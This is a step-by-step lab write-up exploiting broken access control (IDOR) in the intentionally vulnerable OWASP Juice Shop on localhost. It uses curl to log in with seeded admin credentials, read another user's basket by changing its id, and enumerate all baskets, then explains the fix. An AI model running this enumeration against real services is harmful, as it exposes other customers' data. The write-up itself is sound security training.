# A01 — Broken Access Control

> Reading another customer's shopping basket by changing a number in the URL — the server never checks who owns it.

| | |
|---|---|
| **OWASP Top 10:2025** | A01 — Broken Access Control |
| **Juice Shop challenge(s)** | View Basket (⭐⭐), Admin Section (⭐⭐) |
| **Vulnerability class** | IDOR / BOLA (Broken Object-Level Authorization) |
| **Tool used** | `curl` (+ `python3` to pretty-print JSON) |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
Broken Access Control is #1 on the OWASP list. The most common form is **IDOR**: an endpoint exposes an object by a predictable id (`/basket/1`, `/basket/2`, …) and authorizes the *action* ("is the user logged in?") but not the *object* ("does this basket belong to this user?"). Change the id, get someone else's data.

## 2. Prerequisites
- Lab running and score board unlocked ([SETUP.md](SETUP.md)).
- Any valid account to log in with. Here we use the seeded `admin@juice-sh.op` / `admin123`, but **any** registered user works — that's the point.

## 3. Reconnaissance — how you find it
1. Log into the shop in the browser and open **DevTools → Network**.
2. Add something to your basket. You'll see a call like `GET /rest/basket/1` returning *your* basket, with your `BasketId` also embedded in the login response (`authentication.bid`).
3. The id is a **small sequential integer** — the classic IDOR tell. The next question is simply: *what happens if I ask for basket `2`?*

## 4. Exploitation — step by step

### Step 1 — Authenticate and capture a token
```bash
TOKEN=$(curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["authentication"]["token"])')
echo "${TOKEN:0:40}..."
```
Output:
```
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRh...
```
We now hold a valid JWT. Every following request carries `Authorization: Bearer $TOKEN`.

### Step 2 — Request a basket that isn't ours
Our own basket is id `1`. Ask for id `2` instead — nothing else changes:
```bash
curl -s http://localhost:3000/rest/basket/2 \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```
Output (trimmed):
```json
{
    "status": "success",
    "data": {
        "id": 2,
        "coupon": null,
        "UserId": 2,
        "Products": [
            {
                "id": 4,
                "name": "Raspberry Juice (1000ml)",
                "price": 4.99,
                "BasketItem": { "BasketId": 2, "quantity": 2 }
            }
        ]
    }
}
```
The response is `status: success` with `UserId: 2` — a **different user's** basket and its contents. There is no `401`/`403`, no ownership check. That's the vulnerability.

### Step 3 — Iterate (optional)
Because ids are sequential, a short loop enumerates every basket in the shop:
```bash
for id in 1 2 3 4 5; do
  echo "basket $id -> UserId $(curl -s http://localhost:3000/rest/basket/$id \
    -H "Authorization: Bearer $TOKEN" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["UserId"])' 2>/dev/null)"
done
```

## 5. Proof it worked
Reading a basket that isn't yours trips **View Basket**. Confirm:
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"]=="View Basket"])'
# -> ['View Basket']
```

**Admin Section (related).** The admin panel route `/#/administration` is only hidden on the client. Log in as the admin user and browse to it directly — the page loads and calls admin APIs — solving **Admin Section**. Same root cause: authorization enforced in the UI, not on the data.

## Screenshot
![A01 — IDOR reading basket #2 over curl](../screenshots/a01-cli.png)

## 6. Root cause
The route handler loads the basket by the id in the URL and returns it, without comparing the basket's `UserId` to the id inside the caller's JWT. Authentication ≠ authorization.

## 7. Impact
Any logged-in user can read (and, via related endpoints, modify) every other customer's basket and order data — a mass data-exposure and tampering primitive.

## 8. Remediation
- On every object fetch, check ownership: `basket.UserId === req.user.id` (or an explicit role grant).
- Use unguessable identifiers (UUIDs) as defense in depth — but **never** rely on obscurity alone.
- Centralize access-control checks server-side; never enforce them only in the SPA.

## References
- OWASP Top 10: A01 Broken Access Control
- OWASP API Security: API1 Broken Object Level Authorization (BOLA)
